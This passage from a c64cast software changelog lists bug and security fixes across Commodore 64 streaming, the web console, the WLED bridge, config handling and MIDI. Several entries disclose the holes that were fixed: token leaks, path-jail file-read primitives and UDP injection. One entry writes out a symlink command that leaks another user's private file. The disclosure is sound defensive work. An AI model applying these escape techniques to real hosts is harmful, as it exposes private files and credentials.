  `UnicodeEncodeError` for a non-ASCII path instead of the `TRError` family
  every caller in this module is documented to expect, and didn't reject an
  embedded NUL (which would truncate the device's parse early and desync
  the following command's framing) — both are now validated before
  framing. `SerialTransport.drain_text` never overrode the fixed 2s
  `io_timeout` on its underlying `read()`, so the common "nothing to
  drain" case paid a full io_timeout stall instead of returning after its
  own `quiet_s`; it now does, restoring the prior timeout afterward.
  `SerialTransport.recv_exact`'s overall deadline was only checked when a
  read returned nothing, so a link that trickled in at least one byte per
  call never tripped it and could hold `TRClient._lock` indefinitely;
  `TcpTransport.recv_exact` tracked no deadline at all, the same gap with
  no partial mitigation. Both now check a cumulative deadline every
  iteration. Both transports' `drain_text` also had no hard ceiling on
  total time or bytes independent of the quiet-window reset, so a
  misbehaving or hostile device that never quite goes idle could hold the
  drain — and the lock every write/read command needs — open indefinitely;
  both now bail (logged) past a fixed wall-clock/byte cap. Device-supplied
  text (NAK reasons, the Ping status line, the Reset response line) is now
  filtered to printable characters at the transport boundary before it can
  reach a log record or an exception message. `probe()` treated a fully
  empty Ping reply (which `drain_text` returns instead of raising, even
  when the TR is hung or disconnected) the same as a successful-but-blank
  reply, fabricating a "TeensyROM (... firmware)" liveness string for a
  device that sent zero bytes back; it now returns `None`, matching its own
  documented contract. `describe_device` reached past `TRClient` into the
  concrete `SerialTransport` class via `isinstance`; `TRTransport` now
  exposes an optional `serial_number` property (`None` by default) that
  `describe_device` reads polymorphically instead. Two findings from this
  pass are documented rather than fixed, for lack of a way to fix them from
  this client: the wire protocol has no ReadFile-from-storage token, so
  there is no host-side readback/hash check that could run between
  `post_file()` and `launch_file()` beyond the checksum `post_file` already
  verifies device-side; and `_upload`'s pre-delete swallows every delete
  failure, not only "file doesn't exist", because the firmware's FailToken
  carries only free text with no known, stable "not found" pattern to
  narrow the catch against.

- The Ultimate 64's own VIC output stream (`vic_stream.py`) accepted a UDP
  datagram from any sender, not just the machine it asked to stream — a
  spoofed or garbled flood could inject fake frames or grow the partial-frame
  reassembly buffer without bound (it only shrank on a silence timeout, never
  on a byte cap). The receiver now checks the packet's source address and
  caps the reassembly buffer independent of that timeout. `start()` also
  leaked its socket if the streaming request failed with a `SocketDMAError`
  rather than a bare `OSError`; both are now caught. `stats` now reads its
  counters under the receiver's lock.

- **The `video` extra accepts PyAV 19.** A video file whose time base PyAV 19 reports as unset is treated as having no timestamps, as under PyAV 18, instead of every picture and audio packet being read as time zero.

- The virtual WLED device's served `/` control page stopped re-rendering
  after touching almost any control — a slider drag, the color picker, the
  power switch, or saving a preset — because those all keep keyboard focus
  past the interaction, and `render()` skips its rebuild while any input is
  focused (so it won't yank a control mid-drag). Each now blurs once its own
  interaction actually ends, matching what the scene dropdown already did.

- The virtual WLED device (`wled_device.py`, bridge Mode 1) accepted a state
  change POSTed from any origin — a page the operator merely had open in a
  browser tab could pause the show, black the screen, or delete presets, with
  no CORS preflight to stop it. `POST /json` and `/json/state` now reject a
  request whose `Origin` header names a different host than its own; a
  same-origin fetch from the served `/` page or a non-browser client
  (python-wled, Home Assistant) is unaffected. Separately, a client posting a
  preset id past 250 used to silently no-op instead of landing on a free
  slot, and omitting `psave` on a full store silently overwrote preset 250 —
  both now go through the same free-slot search, which reports the store as
  full (rather than picking a stale id) once every slot is taken.

- **The web console has a verbose mode: `-vv` shows its server log, `-vvv`
  adds the access log.** uvicorn builds a process-global logging configuration
  from `uvicorn.Config.__init__`, so every server c64cast starts — `--serve`,
  the `[control]` plane, the WLED device — pinned its own loggers shut the
  moment it was constructed, whatever verbosity the run had asked for. There
  was no `-v` count that answered "what did the phone send us", only "what did
  we send to the Commodore". The servers now install no logging of their own,
  so uvicorn's records ride the program's root logger like every other line:
  `-vv` releases the server log (bind, startup, shutdown), and `-vvv` releases
  the access log — one line per asset a browser fetches, naming every URL
  requested — together with the WebSocket frame log, one line per frame in
  either direction for as long as a console stays connected. Both are
  firehoses, and so both sit behind the same third `v` as the timer reads. A
  default run and `-v` are unchanged: neither shows anything from uvicorn.

  Two consequences beyond the new lines. A uvicorn *error* — a bind failure,
  most likely — used to go straight to stderr through a handler of uvicorn's
  own, so it never reached `--log-file` and never passed the secret-redacting
  formatter on the way; it now does, at every verbosity, alongside the line
  c64cast already logged beside it. And an access line is formatted by c64cast
  rather than by uvicorn: `uvicorn.access: 127.0.0.1:53124 - "GET /api/state
  HTTP/1.1" 200` in place of uvicorn's colored `200 OK`, the status phrase
  being the one field in the second and not the first, and in exchange the
  line picks up the timestamp and level columns every other record has.

- **The web console's build toolchain moved to Vite 8.** Vite 8 bundles with
  Rolldown and minifies stylesheets with Lightning CSS, where Vite 7 used
  Rollup and esbuild, so the committed bundle is rebuilt here with no source
  change behind it. Vite's default `baseline-widely-available` target moved
  with it — from Chrome 107, Edge 107, Firefox 104 and Safari 16 to Chrome 111,
  Edge 111, Firefox 114 and Safari/iOS 16.4 — and both the script and the
  stylesheet are emitted for it, so that is the floor the console's build now
  targets. One consequence is visible in the stylesheet: the two responsive
  breakpoints ship as media-query range syntax, `(width >= 40rem)` in place of
  `(min-width: 40rem)`, which Safari and iOS below 16.4 match at no width,
  leaving them on the narrow layout. That floor is now written out in
  `web/vite.config.ts` rather than inherited from Vite, so a later Vite release
  does not move it on its own.

- The web console's config store (`config_store.py`) treated `[web].token`/
  `token_file`/`viewer_token` and `[control].token`/`viewer_token` as
  ordinary fields: `config_serialize.SECRET_FIELDS` only ever named the DMA
  password, so `describe()`'s form data and `_editable_fields()` handed a
  viewer-role `GET /api/configs/{ref}` the console's own admin token —
  turning a shared "watch the show" link into full control of the host.
  `SECRET_FIELDS` now also names the five token fields, which (matching the
  DMA password) makes `describe()`/`patch()` withhold them and makes a form
  save refuse a file that carries one rather than silently drop it on
  re-serialize. `read()`'s raw `text` still carries any secret verbatim —
  gating that behind the full-token role, or masking a secret assignment in
  it, needs a role in hand and belongs to `web_api`/`auth`, not this store;
  documented on `read()` rather than guessed at here. Alongside it: the
  ref/write jail (`resolve()`) enforced `.toml`-suffix and root-containment
  but let a ref name a file `NON_CONFIG_NAMES`/`NON_CONFIG_DIRS`/the dotfile
  rule already hides from the listing — a read/write primitive for
  `.cargo/config.toml`, `pyproject.toml` and the like on the cwd-fallback
  root; those rules now gate `resolve()` itself, not just `_walk`.
  `_require_writable` decided read-only by the ref's *label* rather than by
  path containment, so a source checkout's cwd root (which physically
  contains the packaged examples underneath it) could reach and overwrite
  them through its own writable label; it now checks containment against
  every root. `_validate_text_and_load` and `read()` handed submitted text
  (or a file already on disk) straight to `config.load_master`, which opens
  an `[ensemble].systems[].config` path verbatim when absolute — a read
  primitive for any file on the host, since a parse failure on the named
  target embeds its path, a source line and a caret; both now refuse before
  the text ever reaches the loader, with a fixed, non-echoing message.

- The web console's media browser (`media_store.py`) listed a directory as a
  browsable entry straight off its unfiltered file list, before the per-file
  symlink-escape check below it ever ran — so a directory whose only
  kind-matching member was a symlink pointing outside its root
  (`ln -s /home/other/private.mp4 assets/videos/leak.mp4`) was still offered
  as a listed entry, and `resolve_file_spec` treats a listed directory as a
  randomizer that picks a member at each scene `setup()`, following that
  symlink onto HDMI — reachable by anyone with local or group write access to
  a media root, not the HTTP surface (uploads only ever create regular
  files). `_candidates` now filters a directory's hits against the jail check
  before deciding whether to yield the containing directory at all, so the
  directory and file listings agree about what's actually inside the root.

- The web console's validate/edit paths (`config_store.py`) had a cluster of
  bugs stemming from the same design: `_capture_errors` attached its
  collector to the shared `c64cast` logger with no thread filter, so a
  `--serve` process's live-session workers (render/audio/DMA, on other
  threads) had their unrelated ERRORs folded into another request's report
  — and, via `_machine_layer_notes`'s unanchored `key not in blame`
  substring test, could misattribute a validation failure to a machine
  setting a short common key (`url`, `path`, `port`, `device`) merely
  happened to share with the failure text. The collector is now filtered to
  its own thread and capped at 200 records; blame now requires a
  word-boundary match on both the key and its section, checked only against
  `report["error"]` (not the captured log); and `_machine_layer_notes` now
  skips `SECRET_FIELDS` keys outright and never echoes a machine setting's
  `value` (only `path`/`section`/`key` — the attribution its own docstring
  argues for). `_validate_text_and_load`'s scratch-file `mkstemp` and the
  write that followed sat above the `try` whose `finally` unlinks it, so a
  write failure (ENOSPC, a remount to read-only) left `.c64cast-check-*.toml`
  behind — invisible to the listing — and escaped as a bare `OSError`
  instead of the `PathRejected` report the `mkstemp` half was already
  careful to produce; both now share one `try`/`except`. `validate_text`
  (and so `write`/`create`) had no size cap of its own — `write` enforced
  `MAX_BYTES` but the scratch file could still take an unbounded POST body
  onto disk first — now shared via one `_require_within_limit` every text
  entry point calls. Lastly, `_apply_edit` setattr'd an edit's raw JSON onto
  a container field (`overlays`, `[scenes.color]`, `hue_corrections`,
  `clips`) with no shape check, so a wrong-shaped value (a string for a
  list, a list of non-tables) reached `config_serialize`'s `[[...]]`
  emitters and raised a bare `TypeError`/`AttributeError`/`ValueError` —
  an unhandled 500 on an authenticated route — instead of `EditRejected`;
  `_apply_edit` now checks the value's shape against the field's own
  dataclass annotation before `setattr`, and `_rewrite`'s re-serialize call
  widens its `except` as a backstop. `describe()` also no longer shadows
  the module's `dataclasses.fields` import with a same-named local (latent
  today, but one field-list lookup away from `TypeError: 'list' object is
  not callable` from inside a request handler).

- The WLED audio-sync broadcaster (`wled_sync.py`, bridge Mode 3) could raise
  an unhandled `AttributeError` out of its emit thread if `stop()` ran between
  a tick's null-check and its `sendto` call; `_emit` now binds the socket to a
  local first. Its running failed-send count is now readable (`send_errors`)
  and `stop()` logs it as a one-line summary when nonzero.

- The WLED sink no longer leaks its two UDP sockets when `start()` is called
  again after the receive thread has died with the sockets still open — the
  old sockets are closed first, and a stale `bind_error` from a prior failed
  start no longer survives into a later successful one.

- The WLED sink no longer re-copies the whole frame buffer on every single
  incoming datagram — publishing is now rate-limited to a real display frame
  budget (1/60s), closing off a minimal-datagram flood as a way to peg a
  core in memcpy. New `[[scenes]]` fields for `type = "wled"`: `sink_allow`
  restricts accepted senders to an IP allowlist (neither wire protocol
  authenticates, so this is the only barrier against another LAN host
  injecting frames into the broadcast), and `sink_ddp_port` / `sink_wled_port`
  move the sink off its two standard ports if something else on the host
  already owns one. The receiver also now logs the first accepted datagram's
  source, and the first datagram a parser rejects, so a silent "nothing on
  screen" is attributable.

- The WLED sink (`wled_sink.py`, bridge Mode 2) rejected the wrong DDP flag as
  a "query" (`0x08` is STORAGE; QUERY is `0x02`), so a real discovery probe
  from LedFx/xLights/Jinx! slipped through as if it were pixel data and a
  STORAGE-flagged pixel packet was silently dropped. A TIME-flagged DDP packet
  (a 4-byte timecode ahead of the pixel payload) was also misparsed — the
  payload slice started 4 bytes early instead of accounting for the longer
  header. Both are now decoded per the DDP flag layout.

- `TokenAuthMiddleware` now unions `PUBLIC_PATHS` into `public_paths` itself
  rather than trusting each caller to, which is what `install_auth`'s
  docstring already promised; the introspection cache is built under a lock,
  so the "built once" comment above it is true even when two cold requests
  arrive together; and an empty `Authorization: Bearer` header (what some
  proxies emit for an unset credential) falls through to the next token
  source instead of suppressing a valid cookie and answering `401`.

- `-u`/`--url`/`$C64CAST_URL` accepted a `user:pass@` netloc (`u64://admin:s3cret@host`)
  and carried it verbatim into `[ultimate64].url` — from which `requests`
  sent it as an HTTP Basic-auth header on every REST call to a device that
  has no HTTP auth of its own, and `--save-settings` both wrote it into
  `settings.toml` and echoed it to stdout in plaintext, directly undercutting
  this project's "the DMA password is env/config-only, never a CLI flag"
  posture for anyone who assumed the URL was where a credential went.
  `connect.parse_connection_uri` now refuses any target carrying userinfo, on
  every scheme, naming `C64CAST_DMA_PASSWORD`/`[ultimate64].dma_password` as
  the place a secret actually belongs. Related connect.py hardening in the
  same pass: the `http(s)://` branch passed the whole target (including its
  `?query` string) through as the base URL while *also* consuming
  `dma_port` out of that same query, so `-u 'http://host?dma_port=64'` left
  `?dma_port=64` inside the string `Ultimate64API` concatenates every REST
  path onto — it now rebuilds the URL from its parts like the `u64://`
  branch already did. A netloc port is now validated the same way on every
  scheme (`u64://host:badport` and `http://host:badport` used to parse
  cleanly into a URL `requests` would only reject deep in the startup probe,
  misdiagnosing as "could not reach the hardware"); `tr://host:2113?tcp_port=x`
  used to skip validating the query param entirely because `port or
  _int_query(...)` only reached the query when the netloc had no port of its
  own (the same typo raised on `tr://host?tcp_port=x` but was silently
  ignored on `tr://host:2113?tcp_port=x`); and an unrecognized or blank
  `?query` key (`?dmaport=64`, `?dma_port=`) is now rejected instead of
  silently parsed as absent, matching the strictness a TOML config already
  gets.

- `Ultimate64API` (`api.py`): a PSID with `load_addr=0` and a `data_offset`
  leaving fewer than 2 payload bytes raised a bare `IndexError` instead of a
  clear `ValueError` while decoding the inline load-address header.
  `cue_song_reinit(song)` with `song` out of `1..num_songs` range (a bad
  caller index, or a stale UI control after switching tunes) reached
  `ParsedPsid.song_is_vsync`'s `speed >> bit` with a negative `bit` and
  raised `ValueError: negative shift count` instead of a message naming the
  actual problem; both now validate up front. `launch_program`,
  `run_sid_player`, and `dump_char_rom` flushed pending DMA writes and, on a
  failed flush, logged a warning but proceeded anyway into an irreversible
  `run_prg` reset that could race ahead of writes it depends on (the SID
  payload, the re-INIT stub, ...) — those three now abort with a
  `RuntimeError` instead. The three also shared one helper for the
  duplicated POST-then-404-to-`RuntimeError` pattern. `self.timeout`, set in
  `__init__` and never read (every call site takes its own `timeout`
  parameter), is removed. `urllib.parse.quote`, imported locally in two
  methods, is now a module-level import alongside the existing `urlparse`
  one.

- **mhires video shimmers less on flat, grainy areas.** `[color].motion_smoothing`
  now defaults to `"auto"`: 0.3 on video scenes and 0.1 on webcam, generative
  and slideshow scenes, where it was 0.25 everywhere. Set a number to pin one
  value for every scene; `motion_smoothing = 0.25` restores the previous look.

- **`-vv` no longer shows the reads c64cast makes on a timer, and `-vvv` is
  new.** The Commodore-key poll reads the machine ten times a second for the
  whole run, so a five-minute session buried `-vv` under ~3,000 HTTP-transport
  lines that said only that the poll was still polling — and `--log-file` grew
  at that rate. Those reads, the launcher scene's idle detector and the
  host-DMA audio servo's ring-pointer read are now held out of `-vv`, which
  leaves it showing the requests an operator is actually asking about. A
  warning raised during one of those reads is not held back: a retry says
  something about the link, which is the whole question. `-vvv` puts the poll
  traffic back, for the run where the poll itself is the suspect — a C= hold
  that never resumes, a launcher scene that never goes idle.

- **`-vv` now does something.** It has always been accepted and has always
  meant exactly what `-v` means: DEBUG is reached at the first `-v`, and no
  code anywhere read a verbosity of 2. It now releases urllib3, whose record
  per HTTP request `-v` holds back at WARNING because it buries everything
  else in the log. No other logger's level moves, so that release is the whole
  of what the second `v` does to the levels. Reach for `-vv` when the question
  is about an Ultimate's REST link itself: a request that never returned, a
  status the application logged only the consequence of. A TeensyROM link
  is serial or raw TCP, so on one of those the second `v` says nothing about
  the link itself.

- `web_static.landing_path` ignored the `directory` override its four
  siblings honor, so a host serving the console from a non-packaged bundle
  computed `/perf` for the startup URL, the read-only link and the setup
  form's login link. Latent (production never passes one), but it made
  `landing_path` the one function there whose answer could not agree with
  what was mounted.

- Whether the appliance setup form may write a replacement admin token is now
  read off the credential resolution's own answer for *where* the running
  token came from, instead of being re-derived from the same environment and
  config reads a few lines away. The two expressions agreed, but a drift in
  either direction is a security failure — a form-written token silently
  outranked (locking the admin out at the next restart) or a deliberately
  configured one overwritten — and one of them was untested. The startup
  banner now also names which file or variable the running token came from,
  which is the only signal an operator gets that a pre-planted token file is
  being adopted.

- `WledBridge`'s pseudo-MAC now passes `usedforsecurity=False` to
  `hashlib.md5`, so constructing it no longer hard-fails on a FIPS-enforcing
  OpenSSL build (the hash is a cosmetic 12-hex-digit identifier, not a
  security primitive).

### Removed

- **`C64_DIAG_CV2`.** The diag tools' index-only camera variable opened
  whatever camera sat at that index. A tool now exits while it is set; use
  `C64_DIAG_CAMERA`, which takes an index, a name substring or a VID:PID.

- **Python 3.11 is no longer supported; c64cast now needs Python 3.12 or
  newer.** An installer running on 3.11 does not install this release: it
  keeps, or picks, the last release that supported 3.11.

- **`scripts/diags/reu_servo_probe.py`.** It tested a host-side servo on the
  REU pump's CIA #1 latch, a design that never shipped: the pump is held to
  the reader by the C64-side governor in its own IRQ handler instead. The
  probe had failed at import since the 8 kHz pump latch was renamed, and its
  latch writes went to CIA #2's Timer A, the NMI sample clock, instead of the
  pump's. `reu_margin_probe.py` measures the pump's lead over the reader.

### Fixed

- **An audio file on the `$D418` DAC no longer plays about 6 % slow and flat
  under a busy scene.** A generative scene that redraws the screen every frame
  writes enough over the bus to cost the NMI player about one tick in twenty,
  in char and bitmap modes alike, so `audio_source = "file"` with
  `[audio].backend = "dac"` played the track that much slow and low. The file is
  now resampled to the rate the C64 actually plays it at. That rate is predicted
  from the scene's writes about a second in, then measured as the track plays,
  so the track keeps its own speed and pitch. Reactive visuals read the
  resampled track's frequency bands at the rate it was resampled to. The
  Ultimate Audio sampler path is unchanged.

- **An audio file on the `$D418` DAC over a hires or mhires scene no longer
  starts slow and flat on an Ultimate 64:** 2.5 to 3.5 % on NTSC, about 4 % on
  PAL. The REU stages those modes' frames, so the scene's writes over the link
  underestimated how many NMI ticks the player loses, and the track played slow
  and low for its first five seconds or so, until a measurement corrected it.
  It now starts at the speed measured on that machine and keeps trimming as it
  plays. An Ultimate II+ and a TeensyROM+ are not measured yet and start as
  before.

- **A TeensyROM+ bitmap video no longer plays slow after losing its write lock
  mid-scene.** A scene that started with WriteC64Spans locked to the sample
  player kept its full-speed tempo when the lock was lost, so the rest of the
  clip played slow until the next scene. It now follows the slower drain, as a
  scene starting unlocked always did.

- **`--calibrate-dac` no longer throws away the tables of SID sockets it did
  not measure, and each machine plays the table measured for it.** A run that
  measured only one socket, or only the single `$D400` chip over a TeensyROM+,
  used to rewrite the whole calibration file and drop every other socket's
  table. It now updates the entries it measured and keeps the rest. On an
  Ultimate 64, playback uses the table of the socketed SID answering `$D400`,
  and the built-in curve when none does; `--calibrate-dac` there stops with an
  error, writing nothing, when no socketed SID answers `$D400`. A TeensyROM+
  or an Ultimate II+ plays the one table measured over it. A table an
  older run on an Ultimate 64 filed without a socket is no longer used; run
  `--calibrate-dac` again with the SID mapped to `$D400`.

- **A `--calibrate-dac` run refused for an unsteady ring now says an earlier
  calibration keeps playing.** The message claimed playback fell back to the
  baked or linear curve even when a calibration from an earlier run was on
  disk, and that earlier table is what plays.

- **`big_text` and `scrolling_text` accept plain strings in `messages`.** Their
  help said `messages = ["HI"]` works, but both refused it with "bad message".
  A plain string now scrolls in the default color, and tables still work.

- **The `posterize` effect now gives exactly `levels` bands, from black to
  white.** An odd level count produced one band too many (`levels = 3` gave
  four), and some counts, such as 8, stopped short of full white.

- **`soap` and `fireworks` start fresh on every lap of a looping playlist.**
  The second time round, `fireworks` used to fade in on sparks left over from
  the previous lap, and `soap` skipped its opening pattern. Every lap now opens
  the way the first did.

- **The `city` interstitial background no longer draws a satellite below its
  sky strip.** A satellite could be placed one column past the right edge, which
  put it at the start of the next screen row, sometimes inside the text band.

- **`--init` offers a scope or launcher scene only the overlays it can run.**
  A waveform, midi or asid scene was offered overlays as if it painted PETSCII,
  so the wizard could add one the config check then rejected, and a launcher
  scene was offered overlays it never draws. The scope scenes now get the
  overlays that work on the hires bitmap they paint, and a launcher gets none.

- **A live `force_palette` with `force_palette_colors = 16`, or with an
  explicit `force_palette_colors` list, now follows the picture as it
  changes.** On webcam, generative and `wled` sink scenes the forced palette
  kept the map it chose in the first second until a shot cut, because it only
  re-installed when the set of C64 colors changed, and with every color in use
  that set never does. It now re-installs once the newer map would repaint
  more than 15 % of the picture.

- **`--doctor` checks the character ROM a `charset_path` points at.** A
  `[preview]` or `big_text` `charset_path` is read ahead of the installed ROM,
  but the report only looked at the installed one, so it could call the ROM
  missing while the run used the configured file, or stay silent about a
  configured file that was missing or not a charset. Each configured path now
  gets its own row: its verdict, or the fallback a missing one leads to.

- **A config or machine-settings file that is not UTF-8 is named in the error.**
  A `settings.toml` or show config saved in another encoding stopped c64cast
  with only "'utf-8' codec can't decode byte …", which said nothing about
  which file was at fault. The error now names the file, says it is not UTF-8,
  and gives the byte offset of the first bad byte.

- **A `[web] token_file` that is not UTF-8 is named in the error.** It used to
  stop `c64cast serve` with a bare decoding error that named neither the file
  nor the setting; it now says which file is not UTF-8 text, without quoting
  any of the secret it holds.

- **A border, background or palette pick from a MIDI controller or the web
  console no longer races the frame being drawn.** A live-tune choice used to
  write `$D020`/`$D021` or drop the screen's dirty cache from the thread that
  received the move; it now takes effect at the start of the next frame. A pick
  made just before a scene change is dropped rather than applied to the next
  scene.

- **An MMC transport command now reaches every system in an ensemble.** A MIDI
  Machine Control SysEx (play, stop, record, …) carries no channel, so it used
  to reach only the first system; it now goes to all of them, as the MIDI clock
  does.

- **A MIDI `jump` mapping to a negative scene, or to `true`/`false`, is now
  refused when the config or controller profile loads.** It used to load and
  then do nothing when pressed; the error now names the cc_map entry.

- **Unplugging a MIDI controller no longer leaves a joystick direction held on
  the C64.** A pad mapped to `joystick` that was down when the controller was
  unplugged used to hold that direction until the program ended; c64cast now
  notices the port is gone within about a second, warns, and releases it.
  Plugged back in, the controller is reconnected on its own, its LED feedback
  output too, with no restart. A separate `[performance].clock_port` device is
  watched the same way: the beat grid holds while it is gone and follows its
  clock again once it is plugged back in.

- **`--midi-setup` no longer takes a negative number as an index.** Removing
  mapping `-1` in the review used to delete the last mapping, and a scene-jump
  pad learned with scene `-1` was saved as a pad that does nothing. Both now
  report the bad index and change nothing.

- **`--midi-setup` no longer calls the LED channel a velocity.** The pad-color
  pass asked for "LED MIDI channel (0-based) velocity"; it now asks for the
  "LED MIDI channel (0-based)".

- **An `[audio].sample_rate` too fast for a PAL machine is refused when
  `system = "auto"` resolves to PAL.** The load-time check could only assume
  NTSC, whose ceiling is higher, so a rate between the two ceilings passed on
  a PAL machine. The rate is now checked again once the machine's standard is
  read, and a live `--doctor` reports it against that standard too.

- **The `[debug].frame_numbers` label on webcam and generative scenes restarts
  at f1 each time the scene comes round.** A looped or repeated scene used to
  carry its frame count over from the previous lap while the timecode beside it
  went back to 0:00.

- **A scene that fails to start is skipped instead of stopping the show.** A
  scene whose setup raised an error (a MIDI scene whose keyboard is unplugged,
  a program the launcher could not send) used to end the whole run with
  "playlist advance failed; aborting". It is now logged, torn down and skipped,
  and the playlist moves on to the next scene. A playlist with only that one
  scene still stops with an error and exit status 1, and so does a playlist
  none of whose scenes can start. A looping clip that cannot start goes back
  to the program it interrupted instead of being set up again on every frame.

- **A launcher scene on `input_source = "kernal"` now times out when the
  program leaves the keyboard buffer full.** Input used to mean "different
  from the first reading", so a program that never drains the buffer looked
  like a player at the keys for the rest of the run. A keyboard reading now
  counts only when it changes between polls; a joystick direction or fire
  button still counts for as long as it is held.

- **A SID tune moved onto the other socket for its chip model no longer plays
  on the wrong chip.** When autoconfig swapped a socket onto the tune's address
  it left the socket already there enabled too, and when that was socket 2 the
  volume pass muted the chip autoconfig had picked. The displaced socket is now
  disabled for the tune and restored afterward.

- **Every web-console session now gets the SID hardware warnings.** The
  one-time warnings about an assumed SID model, the C64's own output playing
  the wrong model, and a multi-SID tune on a single-SID machine were said once
  per process, so under `c64cast serve` only the first session heard them. They
  are now said once per machine connection.

- **A slideshow no longer stalls the picture at each slide change.** The file
  spec is resolved once per pass instead of at every slide, so a `**` glob
  over a large folder no longer runs between frames, and the next picture is
  decoded in the background while the current one is on screen. Large JPEGs
  decode at a reduced scale that still covers what the display mode keeps.

- **A `[control]` or `[wled].listen` port already in use now disables that
  surface by name.** The run used to carry on holding a server that never
  bound, and the WLED device went on advertising the dead port over mDNS, so
  the WLED app discovered a device nothing answered for. The log now says
  "control plane disabled" or "WLED device disabled" with the address, and the
  WLED device is not advertised.

- **Releasing a gate clip played over a URL clip no longer freezes the
  screen.** Landing back in the prior clip rebuilt it, resolving its URL again
  while the render waited; the prior clip is now set up again from the copy
  already built, the way a loop restarts.

- **A `midi` or `asid` scene ends at its `duration_s`.** Both ignored it and
  played until skipped, so the scenes after one never came round. Unset, a
  `midi` or `asid` scene that is the only scene still runs until stopped, as a
  webcam or blank one does; in a rotation it plays the usual 30 seconds.

- **A video scene with `start_s` no longer flashes the frame before its
  start.** When a frame sat exactly on the start time, the one before it was
  briefly queued too, and a busy machine could show it for a frame.

- **A launcher scene can no longer be paused by the program it runs.** A
  program keeps its own bytes where c64cast reads the Commodore, CTRL and
  SHIFT keys, and one could set the Commodore bit and pause the playlist,
  which stopped the idle timeout and `max_duration_s` so the scene never
  ended. While a launcher scene runs, those three keys now do nothing: the
  program owns the keyboard. The idle timeout, `max_duration_s`, MIDI and the
  web console still end or skip the scene, and a pause started from MIDI or
  the web console still resumes on a 3-second Commodore-key hold.

- **Flicker blending and the host-DMA double buffer no longer show two frames
  at once on an Ultimate 64.** A frame could be written into the picture still
  on screen when it started before the C64 had flipped to the previous one,
  showing the frames before and after it together with a jagged seam (about 1
  to 2% of flicker frames). The C64 now reports each flip and the next frame
  waits for it. That costs 2 to 5% of the frame rate in hires and more in
  mhires: with 30 fps content, mhires drops to about 22 frames a second with
  flicker blending and 26 with the double buffer. The Ultimate II+ and
  the TeensyROM+ cannot report a flip and behave as before.

- **An overlay re-activated while its last poll was still waiting on a slow
  peer polls again once that peer answers.** An `obs_status`, `rss`, `weather`
  or `network` overlay reused by a looping single-scene playlist or a
  pause/resume used to stay frozen on its last lines for the rest of the
  activation when its previous request outlived teardown.

- **`rss` and `weather` give up on a server that sends its response a byte at
  a time before the body starts.** The 20-second limit used to begin only
  once the headers had arrived, so a server dripping its TLS handshake, status
  line or headers held the fetch indefinitely; the limit now covers the whole
  exchange.

- **Each `serve` session uses its own machine's palette.** A later session
  kept the first session's host palette and logged an ensemble mismatch
  warning, so colors were matched against the wrong 16 for the rest of the
  daemon's life. The palette is now settled afresh when a session starts.

- **The web console no longer offers the screen stream on an Ultimate II+.**
  The Ultimate II+ firmware has no VIC stream, so the screen view stayed blank
  there. The connect-time probe now withdraws the stream on any device whose
  configuration has no System Mode category, as it already did for System
  Mode itself.

- **Quantized clips still launch when the external MIDI clock disappears.** A
  clock device unplugged, or a DAW that quit, without sending Stop used to
  freeze the beat grid, so a beat- or bar-quantized clip waited until clock
  came back. After two beats of silence the grid now carries on at the last
  measured tempo, and locks back on when clock pulses return. A clock that
  returns after you tapped a tempo carries on from the tapped beat instead of
  jumping the grid back.

- **The video A/V lag summary's minimum buffer depth now reports decode
  headroom instead of always reading 0.** It took the minimum over the whole
  run, including the frames shown after the end of the file, where the buffer
  always drains to nothing. It now covers only the frames before the end of the
  file, says so (`min buffer depth=N before EOF`), and reads `n/a` when no frame
  was shown before it.

- **A `0x30` recipe can no longer stall the C64 with inter-write waits.** The
  number of writes per frame was capped, but their *cost* was not: 28 writes
  each carrying the protocol's maximum wait are over half a 60 Hz NTSC frame for
  a single SID, and two chips already outrun the period. That does not drop a
  frame — the timer fires again before the handler returns, so the 6510 never
  leaves it and the jiffy clock and keyboard scan stop. Each frame is now priced
  against the consume period and its waits scaled down to fit, with a one-time
  warning; every register write still reaches the chip.

- **A `0x31` speed flood can no longer freeze video and starve audio.** The only
  throttle on the ASID retune was dropping a request identical to the one in
  force, which alternating any two rates defeated — and 999 Hz and 1000 Hz are
  both legal, so nothing even warned. Each surviving message cost a blocking
  write plus a round trip on the single DMA link the video path shares, from the
  MIDI reader thread, so an ordinary 60 Hz arrival rate spent most of the link
  budget and let the MIDI input queue grow without bound behind it. Retunes are
  now rate-limited to one per 250 ms; a request inside that window is coalesced
  rather than dropped, so the newest speed still takes effect.

- **A bad `[color].flicker_tolerance` was the one color typo that escaped the
  config check.** It had no whole-config validator, so it raised a plain
  `ValueError` from deep inside the display build — a different exit code from
  every sibling `[color]` field, naming only `[color]` and never the scene an
  override came from — and that raise is only reachable from a scene that paints
  a frame, so a bad value in a SID-only or blank-only playlist was never caught
  at all, `--doctor --skip-probe` included.

- **A bad `[wled].listen` took the whole run down after the hardware was
  already up.** The endpoint was parsed at service-start time, outside the
  guard that is supposed to keep one optional surface from killing a session,
  so `listen = ":70000"` produced a traceback and an unmapped exit code with
  every machine already open, reset and provisioned. It is now rejected by
  `--doctor`-grade config validation *before* any hardware is touched (exit
  `5`, like every other config error), and a failure at bind time disables the
  WLED device and leaves the show running. The same change closes a validator
  gap: `[wled]` was checked by `--doctor` and by nothing else.

- **A `big_text` overlay no longer overwrites the REU audio pump's code, and
  `big_text` on a `blank` display is refused while `[audio].use_reu_pump` is
  on and the scene's audio could run it.** The overlay kept its two shadow registers at `$C100`/`$C101`, where the
  pump's interrupt handler starts, so every frame of the scroll rewrote the
  pump's first two instructions. The shadows now live at `$C01E`/`$C01F`, next
  to the overlay's own handler. On a `blank` display the overlay also takes the
  `$0314` IRQ vector and masks CIA #1, which is the pump's interrupt, so the
  pump stopped refilling and the scene replayed stale audio. The configuration
  is now refused at load with a message naming both settings, except on a
  backend with no REU (the pump is switched off there) and on a `blank`
  scene in an ensemble (which holds no audio). `big_text` on
  `mcm` hooks no interrupt and is unaffected.

- **A `blank` scene now fades to black.** The blank canvas is its background
  color, and the scene fade and the WLED brightness slider dimmed only the
  invisible character colors in front of it, so a blank title card with a
  colored `background` or `border` stayed at full brightness through
  `[playlist].fade_duration_s` and then cut. Both registers now dim with the
  rest of the frame, and a blank scene fades in from black instead of
  opening on its full colors.

- **A span broadcast that ended as a follower system picked it up could stop
  that system's playlist.** The conductor ends the broadcast before its scene
  finishes tearing down, and a follower handling the interrupt in that window
  raised an error out of its run loop. The follower now ignores a broadcast
  that has already ended, and one that ends while it is switching over just
  runs out at once.

- **A C64 that crashes during a scene with $D418 DAC audio now says so and
  ends the scene.** Before, the only sign in the log was a warning that the
  NMI consumer had stalled, while c64cast went on streaming into a machine
